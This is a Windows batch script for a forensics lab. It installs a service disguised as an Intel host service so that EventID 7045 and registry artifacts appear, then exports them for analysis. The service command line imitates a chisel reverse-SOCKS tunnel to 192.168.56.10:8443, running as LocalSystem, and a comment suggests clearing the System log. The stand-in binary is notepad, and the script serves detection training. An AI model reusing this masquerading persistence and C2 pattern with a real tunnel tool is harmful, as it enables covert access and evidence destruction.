@echo off
rem ============================================================================
rem  ev7045 CASE A - hands-on: install a local service (EventID 7045)
rem  Run this ON win11ja114 (172.16.28.114), elevated.
rem  Artifacts produced:
rem    - System log EventID 7045 "A service was installed in the system"
rem        (creator SID = the admin account that ran this)
rem    - HKLM\SYSTEM\CurrentControlSet\Services\IntelSvcHost
rem        (this key's LastWrite == the 7045 time: both at the same instant,
rem         the signature of an install performed through the SCM)
rem  Teaching point: installing a service via the SCM writes the hive key and
rem  raises 7045 at the same moment. A plain "reg add" to the Services key does
rem  NOT raise 7045 - it bypasses the SCM.
rem
rem  SAFETY: IntelSvcHost.exe is a COPY of notepad.exe, not the real chisel.exe,
rem  to avoid Defender detection in the lab. The binPath arguments
rem  (client 192.168.56.10:8443 R:socks) only mimic a chisel reverse-socks C2;
rem  notepad ignores them. The artifact (7045 + hive) is identical whatever the
rem  payload is - that is the point: the trace is "a service was installed",
rem  not what it contained.
rem
rem  Reference: addsvc.cmd in backup .../ersfileserver/scripts/batsvc.zip
rem  (sc create NAME start= auto displayname= ... binpath= ...), adapted here.
rem ============================================================================
echo ev7045 CASE A  %date% %time%

rem --- 1. stage the benign stand-in (copy notepad.exe as IntelSvcHost.exe) ---
if not exist C:\ProgramData\Intel md C:\ProgramData\Intel
copy /y C:\Windows\System32\notepad.exe C:\ProgramData\Intel\IntelSvcHost.exe

rem --- 2. create the service via the SCM (this raises EventID 7045) ---
rem  sc options are "key= value" - a space after '=' is required.
sc create IntelSvcHost binPath= "C:\ProgramData\Intel\IntelSvcHost.exe client 192.168.56.10:8443 R:socks" start= auto type= own DisplayName= "Intel(R) System Host Service" obj= LocalSystem

rem --- 3. verify (service definition and the hive key) ---
sc qc IntelSvcHost
reg query "HKLM\SYSTEM\CurrentControlSet\Services\IntelSvcHost"

rem --- 4. collect the artifacts (export the evidence BEFORE cleanup) ---
rem  These two files are the case_service dataset: the System log (holds the 7045)
rem  and the SYSTEM hive (whose IntelSvcHost key LastWrite == the 7045 time).
rem  Copy them to the analysis host and read with evtx_decode / the regf tools (UTC).
rem  (Tip: "wevtutil cl System" just before step 2 gives a small log that holds
rem   only the 104 "log cleared" + this 7045, as in the shipped dataset.)
if not exist C:\cases md C:\cases
wevtutil epl System C:\cases\System.evtx /ow:true
reg save HKLM\SYSTEM C:\cases\SYSTEM /y
echo collected: C:\cases\System.evtx , C:\cases\SYSTEM

rem --- 5. cleanup (run after collecting the artifacts) ---
rem  sc delete IntelSvcHost
rem  del C:\ProgramData\Intel\IntelSvcHost.exe
